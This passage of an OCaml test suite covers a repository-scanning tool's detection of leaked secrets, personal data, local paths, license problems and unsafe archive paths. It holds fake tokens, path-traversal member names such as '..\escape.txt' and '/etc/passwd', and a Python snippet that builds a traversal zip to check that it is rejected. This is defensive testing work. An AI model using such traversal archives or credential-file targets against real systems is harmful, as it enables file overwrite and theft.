            && contains_sub ~needle:"\"findings\": [" json_out
            && not (contains_sub ~needle:"1122334455667788" json_out))
            "JSON output structured and redacted";
          assert_true "render_sarif_v210"
            (contains_sub ~needle:"\"version\": \"2.1.0\"" sarif_out
            && contains_sub ~needle:"\"artifactLocation\"" sarif_out
            && contains_sub ~needle:"\"ruleId\":\"SEC-003\"" sarif_out)
            "SARIF 2.1.0 output structured";
          assert_true "render_text_summary"
            (contains_sub ~needle:"domain(s)" text_out)
            "Text output includes summary"
      | Error e, _ | _, Error e -> assert_true "parallel_scan" false e)

let test_cross_platform () =
  let tmp = Artifact.make_temp_dir () in
  Fun.protect
    ~finally:(fun () -> Artifact.rm_rf tmp)
    (fun () ->
      (* 1. Windows PATH (;) and PATHEXT resolution *)
      let d1 = Filename.concat tmp "bin1" in
      let d2 = Filename.concat tmp "bin2" in
      Unix.mkdir d1 0o700;
      Unix.mkdir d2 0o700;
      write_text (Filename.concat d1 "alpha.cmd") "@echo off\r\n";
      write_text (Filename.concat d1 "beta.bat") "@echo off\r\n";
      write_text (Filename.concat d1 "beta.exe") "MZ";
      write_text (Filename.concat d2 "alpha.exe") "MZ";
      write_text (Filename.concat d2 "gamma.com") "MZ";
      assert_true "path_sep_win32"
        (Platform.path_sep_for ~win32:true = ';'
        && Platform.path_sep_for ~win32:false = ':')
        "PATH separator matches OS family";
      let win_path = d1 ^ ";" ^ d2 in
      assert_true "win_path_dir_order"
        (Platform.find_in_path_with ~win32:true ~path_env:win_path
           ~pathext:".EXE;.CMD;.BAT;.COM" "alpha"
        = Some (Filename.concat d1 "alpha.cmd"))
        "Windows PATH searches directories in order";
      assert_true "win_pathext_exe_first"
        (Platform.find_in_path_with ~win32:true ~path_env:win_path
           ~pathext:".EXE;.BAT;.CMD" "beta"
        = Some (Filename.concat d1 "beta.exe"))
        "PATHEXT prefers .EXE before .BAT";
      assert_true "win_pathext_bat_first"
        (Platform.find_in_path_with ~win32:true ~path_env:win_path
           ~pathext:".BAT;.EXE" "beta"
        = Some (Filename.concat d1 "beta.bat"))
        "PATHEXT respects custom extension order";
      assert_true "win_path_quoted_default_pathext"
        (Platform.find_in_path_with ~win32:true ~path_env:("\"" ^ d2 ^ "\"")
           "gamma"
        = Some (Filename.concat d2 "gamma.com"))
        "Quoted Windows PATH entry resolves default PATHEXT";
      assert_true "unix_path_no_pathext"
        (Platform.find_in_path_with ~win32:false ~path_env:(d1 ^ ":" ^ d2)
           "beta"
        = None)
        "Unix PATH lookup does not probe Windows extensions";
      (* 2. Cross-platform temp dir selection *)
      let env_win var =
        match var with
        | "TMPDIR" -> Some "/var/tmp"
        | "TEMP" -> Some "D:\\Temp"
        | "TMP" -> Some "D:\\Tmp"
        | _ -> None
      in
      assert_true "temp_dir_win_prefers_temp"
        (Platform.temp_dir_from ~win32:true ~getenv:env_win
           ~fallback:(fun () -> "/fallback")
        = "D:\\Temp")
        "Windows temp_dir prefers TEMP";
      assert_true "temp_dir_unix_prefers_tmpdir"
        (Platform.temp_dir_from ~win32:false ~getenv:env_win
           ~fallback:(fun () -> "/fallback")
        = "/var/tmp")
        "Unix temp_dir prefers TMPDIR";
      assert_true "temp_dir_fallback"
        (Platform.temp_dir_from ~win32:false
           ~getenv:(fun _ -> None)
           ~fallback:(fun () -> "/fallback")
        = "/fallback")
        "temp_dir falls back when env vars are unset";
      (* 3. CRLF & BOM normalization in .airlockignore, LICENSE, README, git diff, commit-msg *)
      let ignore_path = Filename.concat tmp ".airlockignore" in
      write_text ignore_path
        "\xef\xbb\xbf# CRLF ignore file\r\nvendor\\**\r\nNET-001:docs\\*.md\r\n";
      let ignores = Policy.load_ignore_file ignore_path in
      assert_true "crlf_ignore_backslash_path"
        (Policy.is_path_ignored ignores "vendor\\sub\\a.c"
        && Policy.is_path_ignored ignores "vendor/sub/a.c")
        "CRLF .airlockignore matches normalized backslash and slash paths";
      assert_true "crlf_ignore_rule_scoped"
        (Policy.is_rule_ignored ignores ~rule_id:"NET-001" "docs\\net.md"
        && not (Policy.is_rule_ignored ignores ~rule_id:"PATH-001" "docs\\net.md"))
        "CRLF rule-scoped .airlockignore matches only target rule";
      let lic_repo = Filename.concat tmp "crlf_repo" in
      Unix.mkdir lic_repo 0o700;
      write_text (Filename.concat lic_repo "LICENSE")
        "\xef\xbb\xbfMIT License\r\n\r\nPermission is hereby granted, free of charge, to any person obtaining a copy without restriction...\r\n";
      write_text (Filename.concat lic_repo "README.md")
        "\xef\xbb\xbf# Demo\r\n<img\r\n  src=\"https://img.shields.io/badge/License-MIT-green.svg\"\r\n  alt=\"License: MIT\"\r\n/>\r\n";
      let rep = License.audit_repo ~policy:Permissive lic_repo in
      assert_true "crlf_license_and_badge"
        (rep.detected_license = Some Mit && rep.findings = [])
        "CRLF LICENSE and multiline CRLF README badge pass permissive audit";
      let crlf_diff =
        "diff --git a/src/app.c b/src/app.c\r\n"
        ^ "--- a/src/app.c\r\n"
        ^ "+++ b/src/app.c\r\n"
        ^ "@@ -0,0 +1,2 @@\r\n"
        ^ "+int ok = 1;\r\n"
        ^ "+"
        ^ lit [ "const char *p = \"/"; "usr/"; "ho"; "me/"; "bsduser/src\";\r\n" ]
      in
      let diff_fs, _ =
        Git.scan_unified_diff ~policy:Global ~ignores:Policy.empty_ignore
          crlf_diff
      in
      assert_true "crlf_git_diff_path"
        (has_rule "PATH-001" diff_fs
        && List.exists
             (fun f ->
               f.rule_id = "PATH-001"
               && f.location.file = "src/app.c"
               && f.location.line = Some 2)
             diff_fs)
        "CRLF git diff detects FreeBSD home path at exact line 2";
      let crlf_msg = Filename.concat tmp "crlf_msg.txt" in
      write_text crlf_msg
        "\xef\xbb\xbf# Leading git comment\r\nAdd cross-platform helpers\r\n";
      (match Git.check_commit_msg ~policy:Global crlf_msg with
      | Ok res ->
          assert_true "crlf_commit_msg_clean" (res.findings = [])
            "CRLF UTF-8 BOM commit message passes cleanly"
      | Error e -> assert_true "crlf_commit_msg_run" false e);
      (* 4. Backslash-to-slash normalization and SARIF URI rendering *)
      assert_true "norm_rel_backslash"
        (Platform.normalize_rel_path ".\\src\\sub\\file.ml" = "src/sub/file.ml")
        "normalize_rel_path converts backslashes and strips leading dot-slash";
      assert_true "posix_basename_backslash"
        (Platform.posix_basename "src\\sub\\file.ml" = "file.ml")
        "posix_basename extracts basename across backslash separators";
      let win_finding =
        {
          rule_id = "PATH-001";
          severity = Sev_error;
          category = LocalPath;
          message = "Test path finding";
          location =
            {
              file = "src\\sub\\leak.txt";
              line = Some 4;
              column = Some 1;
              member = None;
            };
          snippet = None;
        }
      in
      let sarif =
        Render.render_sarif_from_findings ~policy:Global [ win_finding ]
      in
      assert_true "sarif_uri_forward_slash"
        (contains_sub ~needle:"\"uri\":\"src/sub/leak.txt\"" sarif
        && not (contains_sub ~needle:"src\\\\sub" sarif))
        "SARIF artifactLocation.uri uses forward slashes";
      (* 5. Windows zip traversal rejection (..\escape) *)
      assert_true "unsafe_win_traversal_rel"
        (Artifact.is_unsafe_member_path "..\\escape.txt")
        "rejects ..\\escape.txt";
      assert_true "unsafe_win_traversal_nested"
        (Artifact.is_unsafe_member_path "sub\\..\\..\\escape.txt")
        "rejects nested backslash parent traversal";
      assert_true "unsafe_win_drive_abs"
        (Artifact.is_unsafe_member_path "C:\\evil.txt"
        && Artifact.is_unsafe_member_path "C:evil.txt")
        "rejects Windows drive-qualified member paths";
      assert_true "unsafe_win_unc_and_unix_abs"
        (Artifact.is_unsafe_member_path "\\\\server\\share\\evil.txt"
        && Artifact.is_unsafe_member_path "/etc/passwd")
        "rejects UNC and Unix absolute member paths";
      assert_true "safe_archive_member_paths"
        ((not (Artifact.is_unsafe_member_path "pkg/bin/app..exe"))
        && not (Artifact.is_unsafe_member_path "pkg\\bin\\safe.txt"))
        "allows safe relative archive member paths";
      let py_opt =
        match Platform.find_in_path "python3" with
        | Some _ as p -> p
        | None -> Platform.find_in_path "python"
      in
      match py_opt with
      | Some py -> (
          let bad_zip = Filename.concat tmp "traversal.zip" in
          let code =
            "import sys, zipfile; z = zipfile.ZipFile(sys.argv[1], 'w'); z.writestr('..\\\\escape.txt', 'bad'); z.close()"
          in
          match Artifact.run_cmd py [| py; "-c"; code; bad_zip |] with
          | Ok (0, _, _) ->
              let zout =
                Artifact.scan_file ~policy:Global ~ignores:Policy.empty_ignore
                  ~rel_path:"traversal.zip" ~display_path:bad_zip bad_zip
              in
              assert_true "zip_win_traversal_rejected"
                (List.exists
                   (fun f ->
                     f.rule_id = "ART-001" && f.severity = Sev_error)
                   zout.findings)
                "Windows backslash zip traversal rejected with ART-001 error";
              assert_true "zip_win_traversal_not_extracted"
                (not (Sys.file_exists (Filename.concat tmp "escape.txt")))
                "Traversal payload was not extracted"
          | _ -> assert_true "zip_traversal_create" false "failed to create traversal zip")
      | None -> ())

let test_extra_pii_and_secrets () =
  let scan s =
    Rules.scan_line ~policy:Global ~ignores:Policy.empty_ignore
      ~rel_path:"cfg.txt" ~display_path:"cfg.txt" ~line_no:1 s
  in
  (* PII-002: US SSN *)
  let raw_ssn = lit [ "412"; "-"; "58"; "-"; "9304" ] in
  let f_ssn = scan ("ssn = " ^ raw_ssn) in
  assert_true "pii_ssn_detected" (has_rule "PII-002" f_ssn) "valid SSN detected";
  assert_true "pii_ssn_redacted"
    (List.for_all
       (fun x ->
         match x.snippet with
         | Some sn -> not (contains_sub ~needle:"9304" sn)
         | None -> true)
       f_ssn)
    "SSN digits redacted";
  assert_true "pii_ssn_dummy_ok"
    (scan (lit [ "ssn = 123"; "-"; "45"; "-"; "6789" ]) = [])
    "dummy 123-45-6789 ignored";
  assert_true "pii_ssn_invalid_area_ok"
    (scan (lit [ "id = 666"; "-"; "12"; "-"; "3456" ]) = [])
    "invalid SSA area 666 ignored";
  assert_true "pii_ssn_invalid_900_ok"
    (scan (lit [ "id = 901"; "-"; "12"; "-"; "3456" ]) = [])
    "invalid SSA area >= 900 ignored";
  (* PII-003: Phone numbers *)
  let raw_phone_paren = lit [ "(415"; ") 867"; "-5309" ] in
  let raw_phone_dash = lit [ "312"; "-649"; "-8214" ] in
  let raw_phone_intl = lit [ "+44"; " 20"; " 7946"; " 0958" ] in
  let f_ph1 = scan ("call " ^ raw_phone_paren) in
  assert_true "pii_phone_paren" (has_rule "PII-003" f_ph1)
    "parenthesized NANP phone detected";
  assert_true "pii_phone_redacted"
    (List.for_all
       (fun x ->
         match x.snippet with
         | Some sn -> not (contains_sub ~needle:"5309" sn)
         | None -> true)
       f_ph1)
    "phone digits redacted";
  assert_true "pii_phone_dash" (has_rule "PII-003" (scan ("tel=" ^ raw_phone_dash)))
    "hyphenated NANP phone detected";
  assert_true "pii_phone_intl" (has_rule "PII-003" (scan ("tel: " ^ raw_phone_intl)))
    "international E.164 phone detected";
  assert_true "pii_phone_fictional_555_ok"
    (scan (lit [ "tel = (202"; ") 555"; "-0142" ]) = [])
    "NANP fictional 555-01xx ignored";
  assert_true "pii_phone_dummy_seq_ok"
    (scan (lit [ "tel = 234"; "-567"; "-8901" ]) = [])
    "sequential dummy phone ignored";
  (* PII-004: Luhn-valid formatted payment card *)
  let raw_visa = lit [ "4532"; "-0151"; "-1283"; "-0366" ] in
  let raw_amex = lit [ "3742"; " 454554"; " 00126" ] in
  let bad_luhn = lit [ "4532"; "-0151"; "-1283"; "-0367" ] in
  let test_visa = lit [ "4242"; "-4242"; "-4242"; "-4242" ] in
  let f_card = scan ("card=" ^ raw_visa) in
  assert_true "pii_card_visa" (has_rule "PII-004" f_card)
    "Luhn-valid Visa card detected";
  assert_true "pii_card_redacted"
    (List.for_all
       (fun x ->
         match x.snippet with
         | Some sn -> not (contains_sub ~needle:"0366" sn)
         | None -> true)
       f_card)
    "card digits redacted";
  assert_true "pii_card_amex"
    (has_rule "PII-004" (scan ("amex=" ^ raw_amex)))
    "Luhn-valid Amex card detected";
  assert_true "pii_card_bad_luhn_ok" (scan ("card=" ^ bad_luhn) = [])
    "invalid Luhn checksum ignored";
  assert_true "pii_card_stripe_test_ok" (scan ("card=" ^ test_visa) = [])
    "Stripe 4242 test card ignored";
  (* NET-002: Hardware MAC address *)
  let raw_mac = lit [ "3c:52"; ":82:4a"; ":91:e0" ] in
  let raw_mac_dash = lit [ "A4-83"; "-E7-19"; "-4C-2B" ] in
  let f_mac = scan ("hwaddr=" ^ raw_mac) in
  assert_true "net_mac_colon" (has_rule "NET-002" f_mac)
    "unicast colon MAC detected";
  assert_true "net_mac_redacted"
    (List.for_all
       (fun x ->
         match x.snippet with
         | Some sn -> not (contains_sub ~needle:"91:e0" sn)
         | None -> true)
       f_mac)
    "MAC address redacted";
  assert_true "net_mac_dash" (has_rule "NET-002" (scan ("mac=" ^ raw_mac_dash)))
    "unicast hyphen MAC detected";
  assert_true "net_mac_broadcast_ok" (scan "mac=ff:ff:ff:ff:ff:ff" = [])
    "broadcast MAC ignored";
  assert_true "net_mac_doc_rfc7042_ok" (scan "mac=00:00:5e:00:53:42" = [])
    "RFC 7042 documentation MAC ignored";
  assert_true "net_mac_deadbeef_ok" (scan "mac=de:ad:be:ef:00:01" = [])
    "placeholder deadbeef MAC ignored";
  assert_true "net_mac_multicast_ok" (scan "mac=01:80:c2:00:00:00" = [])
    "multicast MAC ignored";
  (* SEC-001: age secret key *)
  let raw_age =
    lit
      [
        "AGE-SEC";
        "RET-KEY-1";
        "QPZRY9X8GF2TVDW0S3JN54KHCE6MUA7LQPZRY9X8GF2TVDW0S3JN54KHCE";
      ]
  in
  assert_true "sec_age_key" (has_rule "SEC-001" (scan raw_age))
    "age secret key detected";
  (* SEC-004: Modern cloud / AI / chat / registry tokens *)
  let raw_hf = lit [ "h"; "f_"; "AbCdEfGhIjKlMnOpQrStUvWxYz12345678" ] in
  let raw_gl = lit [ "gl"; "pat-"; "AbCdEfGhIjKlMnOpQrSt1234" ] in
  let raw_do =
    lit
      [
        "dop";
        "_v1_";
        "0123456789abcdef0123456789abcdef0123456789abcdef0123456789abcdef";
      ]
  in
  let raw_sg =
    lit
      [
        "S";
        "G.";
        "AbCdEfGhIjKlMnOpQrStUv";
        ".";
        "0123456789ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefg";
      ]
  in
  let raw_tg =
    lit [ "123456789"; ":A"; "A"; "AbCdEfGhIjKlMnOpQrStUvWxYz0123456" ]
  in
  let raw_disc =
    lit
      [
        "MTIzNDU2Nzg5MDEyMzQ1Njc4OTA";
        ".";
        "GhIjKl";
        ".";
        "aB3dE5fG7hI9jK1lM3nO5pQ7rS9tU1vW3xY5";
      ]
  in
  let raw_groq =
    lit [ "gs"; "k_"; "AbCdEfGhIjKlMnOpQrStUvWxYz0123456789abcdefgh" ]
  in
  let raw_dckr = lit [ "dckr"; "_pat_"; "AbCdEfGhIjKlMnOpQrStUvWxYz12" ] in
  assert_true "sec_hf" (has_rule "SEC-004" (scan ("HF=" ^ raw_hf)))
    "Hugging Face token detected";
  assert_true "sec_gitlab" (has_rule "SEC-004" (scan ("GL=" ^ raw_gl)))
    "GitLab PAT detected";
  assert_true "sec_digitalocean" (has_rule "SEC-004" (scan ("DO=" ^ raw_do)))
    "DigitalOcean token detected";
  assert_true "sec_sendgrid" (has_rule "SEC-004" (scan ("SG=" ^ raw_sg)))
    "SendGrid API key detected";
  assert_true "sec_telegram" (has_rule "SEC-004" (scan ("TG=" ^ raw_tg)))
    "Telegram bot token detected";
  assert_true "sec_discord_bot" (has_rule "SEC-004" (scan ("BOT=" ^ raw_disc)))
    "Discord bot token detected";
  assert_true "sec_groq" (has_rule "SEC-004" (scan ("GROQ=" ^ raw_groq)))
    "Groq API key detected";
  assert_true "sec_docker" (has_rule "SEC-004" (scan ("DOCKER=" ^ raw_dckr)))
    "Docker Hub PAT detected";
  (* SEC-007: Signed JWT *)
  let raw_jwt =
    lit
      [
        "ey";
        "JhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.";
        "ey";
        "JzdWIiOiIxMjM0NTY3ODkwIiwibmFtZSI6IlVzZXIifQ.";
        "SflKxwRJSMeKKF2QT4fwpMeJf36POk6yJV_adQssw5c";
      ]
  in
  let f_jwt = scan ("jwt = " ^ raw_jwt) in
  assert_true "sec_jwt" (has_rule "SEC-007" f_jwt) "JWT detected";
  assert_true "sec_jwt_redacted"
    (List.for_all
       (fun x ->
         match x.snippet with
         | Some sn -> not (contains_sub ~needle:"SflKxwRJSMeKKF2" sn)
         | None -> true)
       f_jwt)
    "JWT signature redacted";
  (* SEC-008: Discord & Slack webhook URLs *)
  let raw_disc_wh =
    lit
      [
        "https://dis";
        "cord.com/api/webhooks/";
        "123456789012345678/";
        "AbCdEfGhIjKlMnOpQrStUvWxYz0123456789";
      ]
  in
  let raw_slack_wh =
    lit
      [
        "https://hooks.sla";
        "ck.com/services/";
        "T0123456789/";
        "B0123456789/";
        "AbCdEfGhIjKlMnOpQrStUvWx";
      ]
  in
  let f_dwh = scan ("hook=" ^ raw_disc_wh) in
  assert_true "sec_discord_webhook" (has_rule "SEC-008" f_dwh)
    "Discord webhook URL detected";
  assert_true "sec_discord_webhook_redacted"
    (List.for_all
       (fun x ->
         match x.snippet with
         | Some sn -> not (contains_sub ~needle:"AbCdEfGh" sn)
         | None -> true)
       f_dwh)
    "Discord webhook token redacted";
  assert_true "sec_slack_webhook"
    (has_rule "SEC-008" (scan ("hook=" ^ raw_slack_wh)))
    "Slack webhook URL detected";
  (* SEC-009: Authorization Bearer & Basic headers *)
  let raw_bearer =
    lit
      [
        "Authori";
        "zation: Bea";
        "rer ";
        "Cf9xK2mP7qR4sT8vW1yZ3aB6cD0eF5gH9jK";
      ]
  in
  let raw_basic =
    lit [ "Authori"; "zation: Ba"; "sic "; "YWRtaW46c3VwZXJzZWNyZXRwYXNzMTIz" ]
  in
  let tmpl_bearer = lit [ "Authori"; "zation: Bea"; "rer $CF_API_TOKEN" ] in
  assert_true "sec_bearer_hdr" (has_rule "SEC-009" (scan raw_bearer))
    "Authorization Bearer token detected";
  assert_true "sec_basic_hdr" (has_rule "SEC-009" (scan raw_basic))
    "Authorization Basic token detected";
  assert_true "sec_bearer_template_ok" (scan tmpl_bearer = [])
    "env-var Bearer header ignored";
  (* SEC-010: High-entropy compound secret assignment *)
  let raw_cf_assign =
    lit
      [
        "CLOUDFLARE_API_TO";
        "KEN = \"xK9mP2qR7sT4vW8yZ1aB5cD3eF6gH0jL\"";
      ]
  in
  let raw_env_assign =
    lit [ "SERVICE_BOT_TO"; "KEN=nP7qR4sT8vW1yZ3aB6cD0eF5gH9jK2mX" ]
  in
  let ok_sha_line =
    lit
      [
        "sha256_to";
        "ken = \"a1b2c3d4e5f60718293a4b5c6d7e8f90\"";
      ]
  in
  let ok_path_line =
    lit [ "SIGNING_KE"; "Y = \"/etc/ssl/certs/public.crt\"" ]
  in
  assert_true "sec_high_entropy_quoted"
    (has_rule "SEC-010" (scan raw_cf_assign))
    "high-entropy quoted compound secret detected";
  assert_true "sec_high_entropy_env"
    (has_rule "SEC-010" (scan raw_env_assign))
    "high-entropy unquoted env secret detected";
  assert_true "sec_hash_context_ok" (scan ok_sha_line = [])
    "sha256 line ignored by SEC-010";
  assert_true "sec_path_value_ok" (scan ok_path_line = [])
    "path literal ignored by SEC-010";
  (* AGENT-001: .netrc / .pypirc / hardware SSH key files *)
  let f_netrc =
    Rules.check_path ~policy:Global
      ~rel_path:(lit [ ".net"; "rc" ])
      ~display_path:(lit [ ".net"; "rc" ])
      ()
  in
  assert_true "agent_netrc" (has_rule "AGENT-001" f_netrc)
    ".netrc flagged as sensitive credential file";
  (* Binary ELF extraction of JWT and Discord webhook *)
  let elf_bytes =
    build_synthetic_elf
      [ Bytes.of_string raw_jwt; Bytes.of_string raw_disc_wh ]
  in
  let elf_out =
    Artifact.scan_bytes ~policy:Global ~ignores:Policy.empty_ignore
      ~rel_path:"app" ~display_path:"app" elf_bytes
  in
  assert_true "elf_jwt_and_webhook"
    (has_rule "SEC-007" elf_out.findings && has_rule "SEC-008" elf_out.findings)
    "JWT and webhook detected inside compiled ELF binary"

let test_config_and_custom_rules () =
  let toml =
    "\xef\xbb\xbf# Sample airlock config\r\n\
     policy = \"cleanroom\"\r\n\
     strict = true\r\n\
     [rules]\r\n\
     disable_rules = [\"AI-001\", 'GIT-001',]\r\n\
     enable_rules = [\r\n\
       \"LIC-PERM-001\",\r\n\
     ]\r\n\
     [allow]\r\n\
     allow_email_domains = [\"corp.example\"]\r\n\
     allow_git_email_domains = [\"team.internal\"]\r\n\
     [ignore]\r\n\
     ignore_paths = [\"generated/**\", \"NET-001:docs/*.md\"]\r\n\
     [custom]\r\n\
     forbidden_terms = [\"secret_project_omega\"]\r\n\
     forbidden_files = [\"internal_dump.bin\"]\r\n\
     [cleanroom]\r\n\
     cleanroom_headers = [\"#include <vendor_legacy/hdr.h>\"]\r\n\
     cleanroom_markers = [\"legacy_runtime_sym\"]\r\n\
     [license]\r\n\
     extra_manifest_files = [\"deps.spec\"]\r\n"
  in
  let cfg =
    match Config.parse_toml toml with
    | Ok c -> c
    | Error e ->
        assert_true "cfg_parse_toml" false e;
        Config.default
  in
  assert_true "cfg_policy" (cfg.policy = Some Cleanroom)
    "config policy parsed as cleanroom";
  assert_true "cfg_strict" (cfg.strict = Some true)
    "config strict parsed as true";
  assert_true "cfg_invalid_rejected"
    (match Config.parse_toml "unknown_key = \"oops\"\n" with
    | Error _ -> true
    | Ok _ -> false)
    "unknown config key rejected";
  assert_true "cfg_invalid_policy_rejected"
    (match Config.parse_toml "policy = \"bogus\"\n" with
    | Error _ -> true
    | Ok _ -> false)
    "invalid config policy rejected";
  (* Rule disable/enable & custom terms/files *)
  let ai_line = lit [ "// Genera"; "ted by Gem"; "ini" ] in
  assert_true "cfg_disable_ai_rule"
    (Rules.scan_line ~config:cfg ~policy:Cleanroom ~ignores:Policy.empty_ignore
       ~rel_path:"a.c" ~display_path:"a.c" ~line_no:1 ai_line
    = [])
    "disable_rules suppresses AI-001";
  let cust_line = "name = secret_project_omega" in
  assert_true "cfg_custom_term"
    (has_rule "CUST-001"
       (Rules.scan_line ~config:cfg ~policy:Global ~ignores:Policy.empty_ignore
          ~rel_path:"a.c" ~display_path:"a.c" ~line_no:1 cust_line))
    "forbidden_terms triggers CUST-001";
  let cust_file =
    Rules.check_path ~config:cfg ~policy:Global ~rel_path:"sub/internal_dump.bin"
      ~display_path:"sub/internal_dump.bin" ()
  in
  assert_true "cfg_custom_file" (has_rule "CUST-002" cust_file)
    "forbidden_files triggers CUST-002";
  (* Cleanroom headers/markers *)
  assert_true "cfg_cleanroom_header"
    (has_rule "CLEAN-001"
       (Rules.scan_line ~config:cfg ~policy:Cleanroom
          ~ignores:Policy.empty_ignore ~rel_path:"a.c" ~display_path:"a.c"
          ~line_no:1 "#include <vendor_legacy/hdr.h>"))
    "cleanroom_headers triggers CLEAN-001";
  assert_true "cfg_cleanroom_marker"
    (has_rule "CLEAN-002"
       (Rules.scan_line ~config:cfg ~policy:Cleanroom
          ~ignores:Policy.empty_ignore ~rel_path:"a.c" ~display_path:"a.c"
          ~line_no:1 "sym = legacy_runtime_sym"))
    "cleanroom_markers triggers CLEAN-002";
  let cfg =
    {
      cfg with
      allow_email_domains = [ lit [ "my"; "corp.org" ] ];
      allow_git_email_domains = [ lit [ "team."; "myorg.net" ] ];
    }
  in
  let allowed_email = lit [ "contact: ops@sub."; "my"; "corp.org" ] in
  let allowed_git_a = lit [ "dev@"; "team."; "myorg.net" ] in
  let allowed_git_b = lit [ "dev@"; "my"; "corp.org" ] in
  (* Email domain allowlisting (exact + subdomain) *)
  assert_true "cfg_allow_email_domain"
    (Rules.scan_line ~config:cfg ~policy:Global ~ignores:Policy.empty_ignore
       ~rel_path:"a.txt" ~display_path:"a.txt" ~line_no:1 allowed_email
    = [])
    "allow_email_domains allows subdomain email";
  assert_true "cfg_allow_git_email_domain"
    (Git.is_noreply_or_example_email ~config:cfg allowed_git_a
    && Git.is_noreply_or_example_email ~config:cfg allowed_git_b)
    "allow_git_email_domains allows configured author domains";
  (* Extra manifest file + enable_rules overriding global policy *)
  let poly_line = lit [ "license = \"Poly"; "Form-Strict-1.0.0\"" ] in
  assert_true "cfg_extra_manifest_enabled"
    (has_rule "LIC-PERM-001"
       (Rules.scan_line ~config:cfg ~policy:Global ~ignores:Policy.empty_ignore
          ~rel_path:"deps.spec" ~display_path:"deps.spec" ~line_no:1 poly_line))
    "enable_rules + extra_manifest_files flags deps.spec under global";
  (* Merge & ignore_paths + repo .airlock.toml discovery *)
  let ignores = Policy.merge_config_ignores Policy.empty_ignore cfg in
  assert_true "cfg_ignore_paths"
    (Policy.is_path_ignored ignores "generated/foo.c"
    && Policy.is_rule_ignored ignores ~rule_id:"NET-001" "docs/net.md")
    "ignore_paths merged into ignore set";
  let tmp = Artifact.make_temp_dir () in
  Fun.protect
    ~finally:(fun () -> Artifact.rm_rf tmp)
    (fun () ->
      write_text (Filename.concat tmp ".airlock.toml")
        "policy = \"permissive\"\nforbidden_terms = [\"repo_secret_token\"]\n";
      (match Config.load_effective ~repo_root:tmp () with
      | Ok loaded ->
          assert_true "cfg_load_repo_toml"
            (loaded.policy = Some Permissive
            && List.mem "repo_secret_token" loaded.forbidden_terms)
            "loads repo .airlock.toml automatically"
      | Error e -> assert_true "cfg_load_repo_toml" false e);
      match Config.load_effective ~no_config:true ~repo_root:tmp () with
      | Ok empty ->
          assert_true "cfg_no_config"
            (empty.policy = None && empty.forbidden_terms = [])
            "no_config returns default config"
      | Error e -> assert_true "cfg_no_config" false e)

let test_llvm_exception_profiles_licenses_and_checksums () =
  (* 1. Apache-2.0 LLVM Exception block passes LIC-PERM-001, while standalone GPLv2 still fails *)
  let notices =
    "---- LLVM Exceptions to the Apache 2.0 License ----\n\
     In addition, if you combine or link compiled forms of this Software with\n\
     software that is licensed under the GPLv2 (\"Combined Software\") and if a\n\
     court of competent jurisdiction determines that Section 3 conflicts with\n\
     the conditions of the GPLv2, you may exclude such Section.\n\
     ==============================================================================\n\
     Separate component under GPLv2 license.\n"
  in
  let fs_exc =
    Rules.scan_text ~policy:Permissive ~ignores:Policy.empty_ignore
      ~rel_path:"THIRD_PARTY_NOTICES.txt" ~display_path:"THIRD_PARTY_NOTICES.txt"
      notices
  in
  assert_true "lic_perm_llvm_exc_allows_block_flags_outside"
    (List.length fs_exc = 1
    && (List.hd fs_exc).rule_id = "LIC-PERM-001"
    && (List.hd fs_exc).location.line = Some 7)
    "LLVM Exception allows GPLv2 inside block and still flags line 7 outside";
  (* 2. Single-line SPDX Apache-2.0 WITH LLVM-exception *)
  let spdx_line =
    "SPDX-License-Identifier: Apache-2.0 WITH LLVM-exception (GPLv2 compatible)"
  in
  assert_true "lic_perm_spdx_llvm_exc"
    (Rules.scan_line ~policy:Permissive ~ignores:Policy.empty_ignore
       ~rel_path:"LICENSE" ~display_path:"LICENSE" ~line_no:1 spdx_line
    = [])
    "SPDX Apache-2.0 WITH LLVM-exception does not false-positive";
  (* 3. Wrapped 2-line non-permissive license phrases in LICENSE/NOTICE *)
  let wrapped =
    lit [ "Licensed under Business Sou"; "\nrce License 1.1\n" ]
  in
  assert_true "lic_perm_wrapped_multiline"
    (has_rule "LIC-PERM-001"
       (Rules.scan_text ~policy:Permissive ~ignores:Policy.empty_ignore
          ~rel_path:"NOTICE.txt" ~display_path:"NOTICE.txt" wrapped))
    "wrapped two-line BSL phrase detected in NOTICE.txt";
  let wrapped_word =
    lit [ "Licensed under Business Source\n"; "License 1.1\n" ]
  in
  assert_true "lic_perm_wrapped_word_boundary"
    (has_rule "LIC-PERM-001"
       (Rules.scan_text ~policy:Permissive ~ignores:Policy.empty_ignore
          ~rel_path:"NOTICE.txt" ~display_path:"NOTICE.txt" wrapped_word))
    "word-boundary wrapped BSL phrase detected in NOTICE.txt";
  (* 4. Named profiles in TOML *)
  let prof_toml =
    "[profiles.custom_clean]\n\
     policy = \"cleanroom\"\n\
     strict = true\n\
     forbidden_terms = [\"custom_ban\"]\n"
  in
  (match Config.parse_toml prof_toml with
  | Error e -> assert_true "cfg_profile_parse" false e
  | Ok parsed -> (
      match Config.find_profile parsed "custom_clean" with
      | None -> assert_true "cfg_profile_found" false "profile missing"
      | Some p ->
          assert_true "cfg_profile_values"
            (p.policy = Some Cleanroom
            && p.strict = Some true
            && List.mem "custom_ban" p.forbidden_terms)
            "named profile parsed cleanly"));
  assert_true "cfg_profile_builtin_conflict"
    (match Config.parse_toml "[profiles.global]\nstrict = true\n" with
    | Error _ -> true
    | Ok _ -> false)
    "profile conflicting with built-in policy name is rejected";
  (* 5. 0BSD, CC0-1.0, and local SVG license badge *)
  let tmp = Artifact.make_temp_dir () in
  Fun.protect
    ~finally:(fun () -> Artifact.rm_rf tmp)
    (fun () ->
      let rz = Filename.concat tmp "r_0bsd" in
      Unix.mkdir rz 0o700;
      write_text (Filename.concat rz "LICENSE")
        "Permission to use, copy, modify, and/or distribute this software for any purpose with or without fee is hereby granted.\n";
      write_text (Filename.concat rz "README.md")
        "# Demo\n![License](assets/badges/license-0bsd.svg)\n";
      let rep_z = License.audit_repo ~policy:Permissive rz in
      assert_true "lic_0bsd_and_local_svg"
        (rep_z.detected_license = Some Zero_bsd && rep_z.findings = [])
        "0BSD license and local license-0bsd.svg badge match";
      let rc = Filename.concat tmp "r_cc0" in
      Unix.mkdir rc 0o700;
      write_text (Filename.concat rc "LICENSE")
        "CC0 1.0 Universal\nPublic Domain Dedication\n";
      write_text (Filename.concat rc "README.md")
        "# Demo\n![License: CC0-1.0](https://img.shields.io/badge/License-CC0--1.0-white.svg)\n";
      let rep_c = License.audit_repo ~policy:Permissive rc in
      assert_true "lic_cc0_match"
